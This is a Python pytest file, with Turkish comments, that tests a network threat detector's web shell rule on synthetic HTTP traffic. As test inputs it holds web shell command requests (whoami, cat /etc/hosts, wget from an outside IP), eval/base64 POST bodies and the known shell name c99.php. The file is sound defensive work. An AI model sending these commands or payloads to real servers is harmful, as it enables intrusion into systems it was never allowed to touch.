# tests/test_webshell.py
"""Web shell kullanımı: SEC-WEBSHELL-001."""
import pytest

import config
from modules.app_layer.http import read_http
from modules.models import PacketInfo, ThreatFinding, ThreatSeverity
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
ATTACKER, SERVER = "203.0.113.5", "192.168.1.80"


def _packet(payload: bytes, offset=0.0, *, src=ATTACKER, dst=SERVER, sport=40000, dport=80, **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": "TCP",
        "application_protocol": "HTTP", "length": len(payload) + 54, "src_port": sport, "dst_port": dport,
        "tcp_flags": "PA", "app": read_http(payload),
    }
    return PacketInfo(**(fields | overrides))


def _get(target: str, offset=0.0, *, agent="Mozilla/5.0 (X11; Linux x86_64)", **kwargs) -> PacketInfo:
    return _packet(f"GET {target} HTTP/1.1\r\nHost: a.test\r\nUser-Agent: {agent}\r\n\r\n".encode(), offset, **kwargs)


def _post(body: str, offset=0.0, *, target="/form", **kwargs) -> PacketInfo:
    return _packet(f"POST {target} HTTP/1.1\r\nHost: a.test\r\n\r\n{body}".encode(), offset, **kwargs)


def _reply(status: int, offset: float, *, src=ATTACKER, dst=SERVER, sport=40000) -> PacketInfo:
    """`src` isteği gönderen istemcidir; yanıt ona gider."""
    return _packet(f"HTTP/1.1 {status} X\r\n\r\n".encode(), offset, src=dst, dst=src, sport=80, dport=sport)


SHELL = "/images/a.php?cmd=whoami"
COMMAND, CODE = "Betiğe komut gönderme", "Gövdede çalıştırılacak kod"
KNOWN, UPLOADED = "Bilinen web shell adı", "Yükleme klasöründeki betiğe POST"


def _findings(packets) -> list[ThreatFinding]:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == "SEC-WEBSHELL-001"]


@pytest.mark.parametrize("target", [
    SHELL, "/a.php?cmd=ls+-la", "/a.php?cmd=cat+/etc/hosts", "/a.aspx?command=net+user", "/a.jsp?c=/bin/cat+/etc/hosts",
    "/a.php?0=uname+-a", "/a.php?exec=wget+http://198.51.100.7/b", "/a.PHP5?CMD=id",
])
def test_command_sent_to_a_script(target):
    [finding] = _findings([_get(target), _reply(200, 1)])

    assert finding.severity is ThreatSeverity.HIGH
    assert finding.evidence["attack_techniques"] == [COMMAND]


@pytest.mark.parametrize("body", [
    "ant=@eval(base64_decode($_POST[z0]));&z0=QGluaV9zZXQoImRpc3BsYXlf",
    "z0=QGluaV9zZXQoImRpc3BsYXlf",
    "a=eval(Request.Item[\"z\"],\"unsafe\");",
    "a=@ini_set(\"display_errors\", \"0\");",
])
def test_code_in_body(body):
    [finding] = _findings([_post(body, target="/a.php"), _reply(200, 1)])

    assert finding.severity is ThreatSeverity.HIGH
    assert finding.evidence["attack_techniques"] == [CODE]


@pytest.mark.parametrize("target", [
    "/index.php?cmd=login", "/list.php?c=id", "/list.php?c=dir", "/admin.php?command=list+users", "/api/run?cmd=ls",
    "/a.php?q=whoami", "/a.php?exec=true", "/images/a.php", "/shell.php", "/webshell.html",
])
def test_ordinary_requests_are_silent(target):
    assert _findings([_get(target), _reply(200, 1)]) == []


@pytest.mark.parametrize(("status", "severity"), [
    (200, ThreatSeverity.HIGH), (302, ThreatSeverity.MEDIUM), (404, ThreatSeverity.LOW), (None, ThreatSeverity.MEDIUM),
])
def test_severity_follows_the_reply(status, severity):
    packets = [_get(SHELL)] + ([_reply(status, 1)] if status else [])

    assert _findings(packets)[0].severity is severity


def test_known_name_counts_only_when_answered():
    assert _findings([_get("/x/c99.php"), _reply(404, 1)]) == []
    assert _findings([_get("/x/c99.php")]) == []

    [finding] = _findings([_get("/x/c99.php"), _reply(200, 1)])

    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["attack_techniques"] == [KNOWN]


def _uploads(count: int, *, target="/wp-content/uploads/2024/01/a.php", status=200) -> list[PacketInfo]:
    packets = []
    for i in range(count):
        packets += [_post(f"d={i}", i * 2, target=target), _reply(status, i * 2 + 1)]
    return packets


def test_upload_folder_threshold_is_inclusive():
    threshold = config.WEBSHELL_UPLOAD_POST_THRESHOLD

    assert _findings(_uploads(threshold - 1)) == []
    [finding] = _findings(_uploads(threshold))
    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["attack_techniques"] == [UPLOADED]


@pytest.mark.parametrize("options", [
    {"status": 404}, {"target": "/apps/files/ajax/list.php"}, {"target": "/upload/index.php"},
    {"target": "/uploads/a.jpg"},
])
def test_ordinary_posts_are_silent(options):
    assert _findings(_uploads(config.WEBSHELL_UPLOAD_POST_THRESHOLD * 3, **options)) == []


def test_few_uploads_do_not_hide_a_command():
    [finding] = _findings([*_uploads(1), _get(SHELL, 10), _reply(200, 11)])

    assert finding.severity is ThreatSeverity.HIGH
    assert finding.evidence["request_count"] == 2


def test_evidence_is_complete():
    packets = [
        _get(SHELL), _reply(200, 1), _get("/temiz", 2), _reply(200, 3),
        _post("cmd=id", 4, target="/images/b.php"), _reply(500, 5),
    ]

    [finding] = _findings(packets)

    assert (finding.source, finding.destination, finding.timestamp) == (ATTACKER, SERVER, T0)
    assert finding.evidence == {
        "request_count": 2, "success_status_count": 1, "response_statuses": ["200 (1 kez)", "500 (1 kez)"],
        "attack_techniques": [COMMAND], "web_hosts": ["a.test"],
        "sampled_requests": ["GET /images/a.php [sorgu] whoami", "POST /images/b.php [gövde] id"],
        "first_seen_epoch": T0, "last_seen_epoch": T0 + 4,
        "requested_scripts": ["/images/a.php", "/images/b.php"],
    }
    assert "kanıtlamaz" in finding.description


def test_one_finding_per_pair():
    packets = [_get(SHELL, i, sport=40000 + i) for i in range(50)]
    packets.append(_get(SHELL, 60, src="203.0.113.6"))

    assert [f.source for f in _findings(packets)] == [ATTACKER, "203.0.113.6"]


def test_reply_and_untimed_packets_are_ignored():
    assert _findings([_reply(200, 1)]) == []
    assert _findings([_get(SHELL, epoch_time=0.0)]) == []


def test_ipv6():
    [finding] = _findings([_get(SHELL, src="2001:db8::5", dst="2001:db8::80")])

    assert finding.source == "2001:db8::5"
